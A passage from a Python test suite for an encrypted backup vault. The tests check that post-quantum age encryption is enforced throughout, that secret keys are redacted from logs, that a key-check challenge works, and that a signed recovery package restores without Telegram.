            self.assertFalse(age_at_least((1, 3, 0)))
            self.assertIn("1.3.0", str(e))

    def test_post_quantum_identities_are_redacted(self):
        secret = "AGE-SECRET-" + "KEY-PQ-1" + "Q" * 40
        self.assertNotIn(secret, pctl.redact(f"oops {secret} oops"))
        self.assertNotIn("AGE-PLUGIN-YUBIKEY-1QQQQ", pctl.redact("AGE-PLUGIN-" + "YUBIKEY-1QQQQ"))

    def test_nothing_unencrypted_or_downgraded_passes(self):
        with self.assertRaises(vr.VaultError):
            vr.assert_encrypted(b"PVLT1\nplain", [PQ_SAMPLE])
        classic_file = vr.AGE_MAGIC + b"-> X25519 abc\nxyz\n--- mac\n"
        with self.assertRaises(vr.VaultError):
            vr.assert_encrypted(classic_file, [PQ_SAMPLE])                   # a classical file for a PQ vault
        vr.assert_encrypted(vr.AGE_MAGIC + b"-> mlkem768x25519 abc\nxyz\n--- mac\n", [PQ_SAMPLE])


PQ_KEYGEN = str(Path(vr.age_bin()).with_name("age-keygen")) if shutil.which("age") else "age-keygen"


@unittest.skipUnless(HAVE and age_at_least((1, 3, 0)), "needs age 1.3.0+ (post-quantum)")
class PostQuantumVault(VaultEndToEnd):
    """The same vault with the owner's post-quantum hybrid key: every volume, manifest, key-check file and
    recovery package is encrypted with ML-KEM-768 + X25519 only, and restores with that key."""
    OWNER_KEYGEN = (PQ_KEYGEN, "-pq")

    def test_everything_sent_is_post_quantum(self):
        r = self.push()
        self.assertTrue(r["ok"])
        self.assertEqual(vault.status(self.ctx)["mode"], vr.MODE_PQ)
        export = self.t / "export"
        urllib.request.urlopen(f"{self.api}/_export?dir={export}").read()
        files = list((export / "files").iterdir())
        self.assertGreater(len(files), 3)
        for f in files:
            self.assertEqual(vr.age_stanzas(f.read_bytes()), ["mlkem768x25519"], f.name)
        sh("age-keygen", "-o", str(self.t / "classic.key"))
        with self.assertRaises(vault.VaultError) as e:                       # a classical key would undo it
            vault.recipient_add(sh("age-keygen", "-y", str(self.t / "classic.key")).strip(), "classic", "t")
        self.assertIn("cannot be mixed", str(e.exception))
        code, out, log = self.restore("folder", str(export), "--check")
        self.assertEqual(code, 0, log)
        self.assert_restorable(out, "first\n")

    def test_key_check_challenge(self):
        res = vault.challenge_create(self.ctx, self.t / "recovery")
        blob = Path(res["file"]).read_bytes()
        self.assertTrue(blob.startswith(b"-----BEGIN AGE ENCRYPTED FILE-----"))
        self.assertEqual(res["stanzas"], ["mlkem768x25519"])
        text = vr.age_decrypt(blob, str(self.t / "owner.key")).decode()          # what the owner does on Windows
        code = text.split("Confirmation code: ")[1].split()[0]
        with self.assertRaises(vault.VaultError):
            vault.challenge_verify(self.ctx, "0000-0000-0000-0000")
        self.assertTrue(vault.challenge_verify(self.ctx, code.lower().replace("-", " "), "owner")["verified"])
        self.assertTrue(vault.status(self.ctx)["challenge"]["verified"])
        self.assertNotIn(code, json.dumps(vault.status(self.ctx)))              # only its hash is kept

    def test_recovery_package_restores_without_telegram(self):
        import zipfile
        res = vault.package(pctl, self.ctx, self.t / "recovery")
        self.assertEqual(self.state()["documents"], 0)                           # Telegram was not involved
        z = zipfile.ZipFile(res["file"])
        names = z.namelist()
        self.assertTrue({"vault_restore.py", "Restore-Vault.ps1", "README.txt", "SHA256SUMS"} <= set(names))
        for n in names:
            if n.endswith(".age"):
                self.assertEqual(vr.age_stanzas(z.read(n)), ["mlkem768x25519"], n)
        for line in z.read("SHA256SUMS").decode().splitlines():
            h, n = line.split("  ")
            self.assertEqual(hashlib.sha256(z.read(n)).hexdigest(), h)
        self.assertNotIn(b"correct horse", b"".join(z.read(n) for n in names))     # the restic password only inside age
        unz = self.t / "unzipped"
        z.extractall(unz)
        code, out, log = self.restore("folder", str(unz / "vault"), "--check", "--signer", res["signer"])
        self.assertEqual(code, 0, log)
        self.assert_restorable(out, "first\n")
        line = next(l.strip() for l in log.splitlines() if l.strip().startswith(vr.PROOF))
        self.assertEqual(vault.record_proof(pctl, self.ctx, line, "owner")["gen"], vault.PACKAGE_BASE + 1)
